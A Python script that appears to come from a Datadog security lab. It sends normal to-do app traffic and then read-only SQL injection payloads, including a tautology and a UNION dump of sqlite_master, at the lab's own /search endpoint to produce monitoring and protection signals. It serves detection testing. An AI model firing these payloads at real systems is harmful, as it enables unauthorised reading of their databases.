#!/usr/bin/env python3
"""Generate demo traffic against the lab's to-do app(s): normal usage, then SQL injection.

Phase 1 (legit): health check, add tasks, list, toggle one done, run matching and
non-matching searches. This gives APM its traces and lets IAST see the vulnerable
/search query (it reports the SQL injection from normal traffic).
Phase 2 (attacks): read-only SQL injection payloads against /search, for App and API
Protection attack traces and signals. Nothing destructive: no DROP/UPDATE/stacked
queries (see CLAUDE.md ground rule 2). Only point this at the lab's own apps.

Targets come from terraform outputs unless --url is given: ec2 (infra/aws app_url),
ecs (infra/aws ecs_app_url), azure (infra/azure app_url). Undeployed targets are skipped. Requests carry User-Agent "dd-attack-path-lab-traffic/1.0" for easy filtering.

Usage:
  python3 scripts/generate_traffic.py                      # every deployed app (ec2, ecs, azure)
  python3 scripts/generate_traffic.py --target ecs --rounds 3
  python3 scripts/generate_traffic.py --url http://localhost:8080
"""
import argparse
import re
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

USER_AGENT = "dd-attack-path-lab-traffic/1.0"
INFRA = Path(__file__).resolve().parent.parent / "infra"
# target -> (terraform dir, output holding its URL)
OUTPUTS = {
    "ec2": (INFRA / "aws" / "terraform", "app_url"),
    "ecs": (INFRA / "aws" / "terraform", "ecs_app_url"),
    "azure": (INFRA / "azure" / "terraform", "app_url"),
}
GROUPS = {"all": ["ec2", "ecs", "azure"], "aws": ["ec2", "ecs"], "both": ["ec2", "ecs"]}

TASKS = [
    "Buy milk and eggs",
    "Finish quarterly report",
    "Book dentist appointment",
    "Renew car registration",
    "Call the plumber about the leak",
    "Prepare slides for Monday standup",
]
SEARCHES = ["milk", "report", "dentist", "zzz-no-match"]

# (label, payload) - all read-only against the to-do SQLite database
INJECTIONS = [
    ("boolean tautology", "zzz' OR '1'='1' --"),
    ("UNION schema dump", "zzz' UNION SELECT 1, sql, 0 FROM sqlite_master --"),
    ("UNION version", "zzz' UNION SELECT 1, sqlite_version(), 0 --"),
    ("error-based (lone quote)", "'"),
    ("comment tautology", "%' OR 1=1 /*"),
]


class NoRedirect(urllib.request.HTTPRedirectHandler):
    """Report the app's 302s as-is instead of following them."""

    def redirect_request(self, *_args, **_kwargs):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def request(base, method, path, data=None, timeout=15):
    """Return (status, body, elapsed_ms). Status 0 means unreachable."""
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(base + path, data=body, method=method,
                                 headers={"User-Agent": USER_AGENT})
    start = time.monotonic()
    try:
        with OPENER.open(req, timeout=timeout) as resp:
            status, text = resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as err:  # 3xx (not followed), 4xx, 5xx
        status, text = err.code, err.read().decode("utf-8", "replace")
    except (urllib.error.URLError, TimeoutError, ConnectionError) as err:
        return 0, str(err), int((time.monotonic() - start) * 1000)
    return status, text, int((time.monotonic() - start) * 1000)


def rows(html):
    """Count to-do rows on a rendered page (ignores the 'Nothing yet.' placeholder)."""
    return len([s for s in re.findall(r"<span>(.*?)</span>", html, re.DOTALL) if s != "Nothing yet."])


def log(method, path, status, ms, note=""):
    shown = path if len(path) <= 70 else path[:67] + "..."
    print(f"  {method:<4} {shown:<70} {status or 'ERR':>3} {ms:>5} ms  {note}")


def run_target(name, base, rounds, delay):
    print(f"\n=== {name}: {base}")
    status, _, ms = request(base, "GET", "/healthz")
    log("GET", "/healthz", status, ms)
    if status != 200:
        print(f"  {name} is not healthy/reachable; skipping.")
        return False

    for rnd in range(1, rounds + 1):
        print(f"--- round {rnd}/{rounds}: legit traffic")
        for title in TASKS:
            status, _, ms = request(base, "POST", "/add", {"title": title})
            log("POST", f"/add  title={title!r}", status, ms)
            time.sleep(delay)

        status, html, ms = request(base, "GET", "/")
        log("GET", "/", status, ms, f"{rows(html)} rows")
        ids = re.findall(r'/toggle/(\d+)"', html)
        if ids:
            status, _, ms = request(base, "POST", f"/toggle/{ids[0]}")
            log("POST", f"/toggle/{ids[0]}", status, ms)
        time.sleep(delay)

        for term in SEARCHES:
            path = "/search?" + urllib.parse.urlencode({"q": term})
            status, html, ms = request(base, "GET", path)
            log("GET", path, status, ms, f"{rows(html)} rows")
            time.sleep(delay)

        print(f"--- round {rnd}/{rounds}: SQL injection payloads")
        _, html, _ = request(base, "GET", "/search?" + urllib.parse.urlencode({"q": "zzz-no-match"}))
        baseline = rows(html)
        for label, payload in INJECTIONS:
            path = "/search?" + urllib.parse.urlencode({"q": payload})
            status, html, ms = request(base, "GET", path)
            if status == 403:
                note = "BLOCKED (App and API Protection)"
            elif status >= 500:
                note = "server error (query broke)"
            elif status == 200:
                leaked = rows(html) - baseline
                note = f"{leaked} rows leaked" if leaked > 0 else "no extra rows"
            else:
                note = ""
            log("GET", path, status, ms, f"[{label}] {note}")
            time.sleep(delay)
    return True


def terraform_output(tf_dir, key):
    try:
        out = subprocess.run(["terraform", f"-chdir={tf_dir}", "output", "-raw", key],
                             capture_output=True, text=True, check=False)
    except FileNotFoundError:
        sys.exit("terraform not found; pass --url instead.")
    value = out.stdout.strip()
    return value if out.returncode == 0 and value.startswith("http") else None


def main():
    parser = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    parser.add_argument("--target", choices=["ec2", "ecs", "azure", "aws", "all", "both"], default="all",
                        help="aws = ec2+ecs (both is an alias); all = ec2+ecs+azure")
    parser.add_argument("--url", help="explicit base URL (skips terraform outputs)")
    parser.add_argument("--rounds", type=int, default=1)
    parser.add_argument("--delay", type=float, default=0.5, help="seconds between requests")
    args = parser.parse_args()

    if args.url:
        targets = [("custom", args.url.rstrip("/"))]
    else:
        names = GROUPS.get(args.target, [args.target])
        targets = []
        for name in names:
            tf_dir, key = OUTPUTS[name]
            url = terraform_output(tf_dir, key)
            if url:
                targets.append((name, url.rstrip("/")))
            else:
                print(f"note: no '{key}' output in {tf_dir.relative_to(INFRA.parent)}; skipping {name}")
        if not targets:
            sys.exit("no targets: deploy first or pass --url")

    ok = [run_target(name, url, args.rounds, args.delay) for name, url in targets]
    print("\nDone. In Datadog, filter on @http.useragent:" + USER_AGENT)
    sys.exit(0 if all(ok) else 1)


if __name__ == "__main__":
    main()
